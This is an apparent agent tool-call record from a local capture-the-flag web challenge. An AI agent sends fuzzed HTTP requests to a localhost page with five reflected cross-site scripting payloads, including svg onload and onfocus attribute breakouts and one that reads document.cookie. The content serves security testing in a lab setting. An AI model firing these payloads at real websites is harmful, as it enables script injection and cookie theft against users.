# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用可执行 payload 验证挑战校验逻辑与 flag 获取路径","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":5,"packet":"GET /page?name={{urlescape({{params(p)}})}} HTTP/1.1\r\nHost: 127.0.0.1:33078\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n","timeout":10,"variables":{"p":["\"\u003e\u003csvg/onload=alert(1)\u003e","alert(1)","\"\u003e\u003csvg/onload=alert(document.cookie)\u003e","\"\u003e\u003csvg/onload=alert(1)\u003e\u003c/svg\u003e","\"onfocus=alert(1) autofocus x=\""]}},"identifier":"probe_flag_condition"}
```

